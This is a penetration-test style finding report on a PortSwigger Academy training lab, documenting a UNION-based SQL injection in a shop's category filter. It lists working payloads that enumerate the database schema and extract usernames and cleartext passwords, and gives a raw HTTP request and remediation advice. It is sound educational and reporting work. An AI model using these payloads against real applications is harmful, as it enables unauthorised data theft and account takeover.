# SQLI-009: SQL injection UNION attack — retrieving data from other tables

**Author:** Badal Singh
**Date:** 20/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection UNION attack, retrieving data from other tables

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-009 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, three sequential UNION-based requests, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /filter?category=` on the shop application |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `category` parameter is vulnerable to SQL injection and supports UNION-based attacks. With the column count and text-accepting columns already established (two columns, both accepting text), an attacker can use the same injection point to enumerate `INFORMATION_SCHEMA` metadata and then directly read any table the database account can access. The underlying query is most likely of this form:

```sql
SELECT name, description FROM products WHERE category = '<input>' AND released = 1
```

Unlike the earlier non-Oracle and Oracle content-listing findings (SQLI-005, SQLI-006), this lab's schema uses plain, unrandomized names — a table literally named `USERS` with columns `USERNAME` and `PASSWORD` — making the enumeration and extraction steps especially direct.

## Steps to reproduce

1. Enumerate application tables:
   `/filter?category=Pets'+UNION+SELECT+TABLE_NAME,NULL+FROM+INFORMATION_SCHEMA.TABLES--+-`
   The response lists PostgreSQL system tables alongside the application's own `USERS` table. See Figure 1.
2. Enumerate the columns of that table:
   `/filter?category=Pets'+UNION+SELECT+COLUMN_NAME,NULL+FROM+INFORMATION_SCHEMA.COLUMNS+WHERE+TABLE_NAME='users'--+-`
   The response lists the column names `email`, `password`, and other fields belonging to the `users` table. See Figure 2.
3. Extract the data directly:
   `/filter?category=Pets'+UNION+SELECT+USERNAME,PASSWORD+FROM+USERS--+-`
   The response renders stored credentials in cleartext, including the `administrator` account with password `jvawbg7e9288a8abpkqg`. See Figure 3.

## Impact

An unauthenticated attacker can enumerate the full database schema and extract arbitrary table contents, including application usernames and passwords in cleartext. Because the extracted credentials included the `administrator` account, this finding results in full account takeover of the highest-privilege user. The risk is rated High, consistent with the equivalent findings in SQLI-005 and SQLI-006.

The same secondary issue observed previously applies here: passwords are stored in cleartext rather than hashed, which compounds the severity of this finding independently of the injection vulnerability itself.

## Evidence

![Figure 1: UNION query against INFORMATION_SCHEMA.TABLES, rendered response showing the application table USERS among PostgreSQL system tables (session cookie redacted)](evidence/sqli-lab9-tables.png)

*Figure 1: Rendered response to the `INFORMATION_SCHEMA.TABLES` enumeration query, showing the `USERS` table among default PostgreSQL system tables. Session cookie redacted.*

![Figure 2: UNION query against INFORMATION_SCHEMA.COLUMNS for the users table, rendered response showing the email and password columns (session cookie redacted)](evidence/sqli-lab9-columns.png)

*Figure 2: Rendered response to the `INFORMATION_SCHEMA.COLUMNS` query scoped to `table_name='users'`, showing the `email` and `password` columns. Session cookie redacted.*

![Figure 3: Final extraction query reading USERNAME and PASSWORD from USERS, rendered response showing the administrator account's cleartext password (URL bar visible, session cookie not shown in this frame)](evidence/sqli-lab9-extraction.png)

*Figure 3: Rendered response to the final payload, returning the cleartext password `jvawbg7e9288a8abpkqg` for the `administrator` account.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot be used to query arbitrary tables or schema metadata.
- **Defense in depth:**
  - Apply least-privilege database accounts: the application's database user should not have read access to `INFORMATION_SCHEMA` or to any table it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Pets'+UNION+SELECT+USERNAME,PASSWORD+FROM+USERS--+- HTTP/2
Host: 0a8200ac032df00b81234d6600600098.web-security-academy.net
Cookie: session=[REDACTED]
Referer: https://0a8200ac032df00b81234d6600600098.web-security-academy.net/filter?category=Pets
```
